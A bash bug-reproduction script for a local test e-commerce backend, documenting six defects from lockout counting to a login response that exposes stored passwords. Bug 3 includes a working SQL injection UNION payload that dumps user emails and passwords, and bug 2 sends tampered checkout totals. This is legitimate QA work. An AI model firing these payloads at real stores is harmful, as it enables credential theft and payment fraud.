#!/usr/bin/env bash
# Reproduce the functional bugs reported in GitHub Issues (read-only against the SUT code; sends HTTP requests only).
# Usage: bash scripts/repro-bugs.sh <1-6>      (run `bash scripts/start-sut.sh` first for a clean DB / no lockout)
#   1 lockout counter and duration   2 checkout trusts client total_amount, cart not cleared
#   3 search SQL built by string interpolation   4 unknown product id -> 200 {}   5 price type depends on id parity
#   6 login response contains the stored password
B=${BASE:-http://localhost:3000}
J='Content-Type: application/json'
show() { printf '\n$ %s\n' "$*"; }
# http <method> <path> [json-body] [extra curl args]: prints "HTTP <code>" then the body (first 300 chars)
http() {
  local m=$1 p=$2 d=$3; shift 3
  local extra=""; [ $# -gt 0 ] && extra=" -H 'Authorization: Bearer <token>'"
  show "curl -s -X $m '$B$p'${d:+ -d '$d'}$extra"
  local out; out=$(curl -s -m 10 -o /tmp/repro-body.$$ -w '%{http_code}' -X "$m" "$B$p" -H "$J" ${d:+-d "$d"} "$@")
  printf 'HTTP %s\n' "$out"; head -c 300 /tmp/repro-body.$$; echo; rm -f /tmp/repro-body.$$
}
token() { curl -s -X POST "$B/api/login" -H "$J" -d '{"email":"test@eshop.com","password":"Test1234!"}' | python3 -c 'import sys,json;print(json.load(sys.stdin)["token"])'; }

case "${1:-}" in
1)
  echo "== Bug 1: lockout. Spec FR-02: counter +1 per wrong login, lock at >= 3, lock 30 s. Fresh account, wrong password:"
  curl -s -o /dev/null -X POST "$B/api/register" -H "$J" -d '{"name":"Lock Probe","email":"lockprobe@example.com","password":"Right123!"}'
  for i in 1 2 3; do http POST /api/login '{"email":"lockprobe@example.com","password":"wrong"}'; done
  echo; echo "-- the correct password is refused as well (the lock was set by the 2nd wrong attempt, not the 3rd):"
  http POST /api/login '{"email":"lockprobe@example.com","password":"Right123!"}'
  echo; echo "-- cause: server.js 'login_attempts + 2' and 'Date.now() + 180000'. DB state after only 2 wrong attempts:"
  sqlite3 "${SUT_DB:-../eshop-sut-fithcmus/backend/database.sqlite}" "select email, login_attempts, locked_until, strftime('%s',locked_until)-strftime('%s','now') as secs_left from users where email='lockprobe@example.com';" 2>/dev/null || echo "(sqlite3 not available)"
  ;;
2)
  echo "== Bug 2: checkout. Spec FR-08: backend recomputes the total from the cart, ignores client total_amount, clears the cart."
  T=$(token); A="Authorization: Bearer $T"
  http POST /api/cart '{"id":1,"name":"Item","price":100000,"quantity":1}' -H "$A"
  http POST /api/checkout '{"total_amount":1,"shipping_address":"x"}' -H "$A"
  http POST /api/checkout '{"total_amount":-500000,"shipping_address":"x"}' -H "$A"
  echo; echo "-- cart after checkout (should be empty):"
  http GET /api/cart '' -H "$A"
  echo; echo "-- stored orders:"
  http GET /api/orders/my-orders '' -H "$A"
  ;;
3)
  echo "== Bug 3: search is concatenated into SQL (server.js:144) and the DB error is returned as HTML (server.js:149)."
  http GET "/api/products?search='" ''
  show "UNION payload: search=zzz%' UNION SELECT id,email,password,role,name,id FROM users --  (a read-only search returns the users table)"
  curl -s -m 10 -G "$B/api/products" --data-urlencode "search=zzz%' UNION SELECT id,email,password,role,name,id FROM users --" | python3 -c '
import sys,json
rows=json.load(sys.stdin); print("HTTP 200,",len(rows),"rows; first two (name=email, price=password):")
for r in rows[:2]: print(" ",{k:r[k] for k in ("id","name","price","description")})'
  ;;
4)
  echo "== Bug 4: unknown product id returns 200 with an empty object (server.js:161), a client cannot tell it from success."
  http GET /api/products/99999 ''
  http GET /api/products/abc ''
  ;;
5)
  echo "== Bug 5: price is a string for even ids and a number for odd ids (server.js:162)."
  for i in 1 2 3 4; do http GET /api/products/$i ''; done
  ;;
6)
  echo "== Bug 6: login response includes the whole users row, with the stored plaintext password."
  show "curl -s -X POST '$B/api/login' -d '{\"email\":\"test@eshop.com\",\"password\":\"Test1234!\"}' | python3 -m json.tool (token shortened)"
  curl -s -m 10 -X POST "$B/api/login" -H "$J" -d '{"email":"test@eshop.com","password":"Test1234!"}' | python3 -c '
import sys,json
d=json.load(sys.stdin); d["token"]=d["token"][:20]+"..."; print(json.dumps(d,indent=2,ensure_ascii=False))'
  ;;
*) sed -n 2,6p "$0"; exit 1;;
esac
